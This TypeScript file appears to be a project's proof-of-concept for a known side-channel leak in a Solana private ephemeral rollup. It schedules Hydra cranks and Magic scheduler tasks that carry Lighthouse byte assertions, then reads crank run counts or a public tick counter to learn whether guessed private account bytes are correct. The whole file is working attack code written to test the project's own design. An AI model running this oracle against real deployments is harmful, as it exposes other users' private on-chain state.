// The scheduled-instruction attack (doc 05, "Known leak"), through Hydra and through the
// Magic program's task scheduler. A stranger asks "do these bytes of this account equal
// these values?" and learns the answer from a public effect: Hydra counts a crank's runs,
// and a task ends with a tick of the S5 spike's public counter. Values asserted are kept in
// memory only; evidence gets counts.
import { Keypair, PublicKey, TransactionInstruction } from "@solana/web3.js";
import { Buffer } from "node:buffer";
import fs from "node:fs";
import os from "node:os";
import { decodeCrank, EPHEMERAL_VAULT, HYDRA_PROGRAM, MAGIC_CONTEXT, MAGIC_PROGRAM, observer, type Per, randomBytes, sleep, u64 } from "./lib.ts";

const LIGHTHOUSE = new PublicKey("L2TExMFKdjpN9kozasaurPirfHy9P8sbXoAN1qA3S95");
const SPIKE = `${os.homedir()}/.config/solana/market-holdem/spike`;
const SPIKE_PROGRAM = new PublicKey("AyptU6ohidL3o9FmQej6JAtHSssCNEeMBV6cbch15wA6");
const u32 = (n: number) => { const b = Buffer.alloc(4); b.writeUInt32LE(n); return b; };
const u16 = (n: number) => { const b = Buffer.alloc(2); b.writeUInt16LE(n); return b; };

/** One byte of `account` at `offset` equals `value` (Lighthouse AssertAccountData, u8, equal). */
export const byteIs = (account: PublicKey, offset: number, value: number) => {
  if (offset > 127) throw new Error("offsets above 127 need a longer encoding");
  return new TransactionInstruction({ programId: LIGHTHOUSE, keys: [{ pubkey: account, isSigner: false, isWritable: false }], data: Buffer.from([2, 0, offset, 1, value & 0xff, 0]) });
};
/** All of `bytes` at `offset`, one assertion per byte. */
export const bytesAre = (account: PublicKey, offset: number, bytes: ArrayLike<number>) => Array.from(bytes, (v, i) => byteIs(account, offset + i, v));

export interface Guess { name: string; asserts: TransactionInstruction[] }

export class Attacker {
  private live = new Set<string>();
  private tasks = new Set<bigint>();
  private constructor(readonly key: Keypair, readonly per: Per, readonly ticker: PublicKey, private readonly tick: TransactionInstruction) {}
  /** The wallet S6 delegated to the TEE, so a stranger can pay crank rent on the PER. */
  static async open(): Promise<Attacker> {
    const read = (n: string) => Keypair.fromSecretKey(Uint8Array.from(JSON.parse(fs.readFileSync(`${SPIKE}/${n}.json`, "utf8"))));
    const key = read("s6-sponsor"), owner = read("owner");
    const ticker = PublicKey.findProgramAddressSync([Buffer.from("ticker"), owner.publicKey.toBuffer()], SPIKE_PROGRAM)[0];
    const idl = JSON.parse(fs.readFileSync(new URL("../../spikes/per-spike/target/idl/per_spike.json", import.meta.url), "utf8"));
    const disc = Buffer.from(idl.instructions.find((i: any) => i.name === "advance").discriminator);
    const tick = new TransactionInstruction({ programId: SPIKE_PROGRAM, keys: [{ pubkey: ticker, isSigner: false, isWritable: true }, { pubkey: new PublicKey("Sysvar1nstructions1111111111111111111111111"), isSigner: false, isWritable: false }], data: disc });
    return new Attacker(key, await observer(key), ticker, tick);
  }
  lamports = async () => (await this.per.account(this.key.publicKey))?.lamports ?? 0n;
  async ticks(): Promise<number> {
    const d = (await this.per.account(this.ticker))!.data;
    return Buffer.from(d).readUInt32LE(8 + 32 + 32 + 4 + 4); // Ticker: discriminator, authority, crank, steps, crank_steps, calls
  }

  // ---------- Hydra ----------
  private hydraCreate(seed: Uint8Array, crank: PublicKey, slot: number, ixs: TransactionInstruction[]) {
    const enc = (i: TransactionInstruction) => Buffer.concat([Buffer.from([i.keys.length]), u16(i.data.length), i.programId.toBuffer(), ...i.keys.flatMap((k) => [Buffer.from([k.isWritable ? 2 : 0]), k.pubkey.toBuffer()]), i.data]);
    const k = this.key.publicKey;
    return new TransactionInstruction({ programId: HYDRA_PROGRAM, keys: [{ pubkey: k, isSigner: true, isWritable: true }, { pubkey: crank, isSigner: false, isWritable: true }, { pubkey: EPHEMERAL_VAULT, isSigner: false, isWritable: true }, { pubkey: MAGIC_PROGRAM, isSigner: false, isWritable: false }],
      data: Buffer.concat([Buffer.from([0]), seed, k.toBuffer(), u64(BigInt(slot + 30)), u64(25n), u64(0n), u64(0n), u32(200_000), ...ixs.map(enc)]) });
  }
  private hydraCancel(crank: PublicKey) {
    const k = this.key.publicKey;
    return new TransactionInstruction({ programId: HYDRA_PROGRAM, keys: [{ pubkey: k, isSigner: true, isWritable: true }, { pubkey: crank, isSigner: false, isWritable: true }, { pubkey: k, isSigner: false, isWritable: true }, { pubkey: EPHEMERAL_VAULT, isSigner: false, isWritable: true }, { pubkey: MAGIC_PROGRAM, isSigner: false, isWritable: false }], data: Buffer.from([2]) });
  }
  /** Each guess runs as its own crank, all at once. Result: how often each crank ran
   *  (more than 0 means the guess was right), or null if it could not be scheduled. */
  async hydra(guesses: Guess[], waitMs = 2200): Promise<Record<string, number | null>> {
    const slot = await this.per.call<number>("getSlot");
    const made = await Promise.all(guesses.map(async (g) => {
      const seed = randomBytes(32), crank = PublicKey.findProgramAddressSync([Buffer.from("crank"), this.key.publicKey.toBuffer(), seed], HYDRA_PROGRAM)[0];
      this.live.add(crank.toBase58());
      try {
        await this.per.send([this.hydraCreate(seed, crank, slot, g.asserts)]);
        return [g.name, crank] as const;
      } catch {
        this.live.delete(crank.toBase58());
        return [g.name, null] as const;
      }
    }));
    await sleep(waitMs);
    const out: Record<string, number | null> = {};
    await Promise.all(made.map(async ([n, c]) => {
      if (!c) return void (out[n] = null);
      const d = await this.per.account(c);
      out[n] = d ? Number(decodeCrank(d.data).executed) : null;
      await this.cancel(c);
    }));
    return out;
  }
  private async cancel(c: PublicKey) {
    for (let i = 0; i < 4 && (await this.per.account(c)); i++) await this.per.send([this.hydraCancel(c)]).catch(() => sleep(300));
    if (!(await this.per.account(c))) this.live.delete(c.toBase58());
  }

  // ---------- Magic task scheduler ----------
  private taskIx(id: bigint, ixs: TransactionInstruction[]) {
    const ser = (i: TransactionInstruction) => Buffer.concat([i.programId.toBuffer(), u64(BigInt(i.keys.length)), ...i.keys.flatMap((k) => [k.pubkey.toBuffer(), Buffer.from([+k.isSigner, +k.isWritable])]), u64(BigInt(i.data.length)), Buffer.from(i.data)]);
    return new TransactionInstruction({ programId: MAGIC_PROGRAM, keys: [{ pubkey: this.key.publicKey, isSigner: true, isWritable: true }, { pubkey: MAGIC_CONTEXT, isSigner: false, isWritable: true }],
      data: Buffer.concat([u32(6), u64(id), u64(250n), u64(4n), u64(BigInt(ixs.length)), ...ixs.map(ser)]) });
  }
  private taskCancel = (id: bigint) => new TransactionInstruction({ programId: MAGIC_PROGRAM, keys: [{ pubkey: this.key.publicKey, isSigner: true, isWritable: true }, { pubkey: MAGIC_CONTEXT, isSigner: false, isWritable: true }], data: Buffer.concat([u32(7), u64(id)]) });
  /** One task at a time, because they all tick the same counter. Result: ticks seen. */
  async magic(guesses: Guess[], waitMs = 2000): Promise<Record<string, number | null>> {
    const out: Record<string, number | null> = {};
    for (const g of guesses) {
      const id = BigInt(Date.now()) * 1000n + BigInt(Math.floor(Math.random() * 1000)), t0 = await this.ticks();
      this.tasks.add(id);
      try {
        await this.per.send([this.taskIx(id, [...g.asserts, this.tick])]);
      } catch {
        out[g.name] = null;
        this.tasks.delete(id);
        continue;
      }
      await sleep(waitMs);
      await this.per.send([this.taskCancel(id)]).then(() => this.tasks.delete(id), () => {});
      await sleep(400);
      out[g.name] = (await this.ticks()) - t0;
    }
    return out;
  }

  /** Cancels whatever is left. Returns how many Hydra cranks still exist, and whether the
   *  counter still moves (a task still running). */
  async cleanUp(): Promise<{ hydra_cranks_left: number; tasks_cancel_failed: number; counter_moving: boolean }> {
    for (const c of [...this.live]) await this.cancel(new PublicKey(c));
    for (const id of [...this.tasks]) await this.per.send([this.taskCancel(id)]).then(() => this.tasks.delete(id), () => {});
    const a = await this.ticks();
    await sleep(3000);
    return { hydra_cranks_left: this.live.size, tasks_cancel_failed: this.tasks.size, counter_moving: (await this.ticks()) !== a };
  }
}
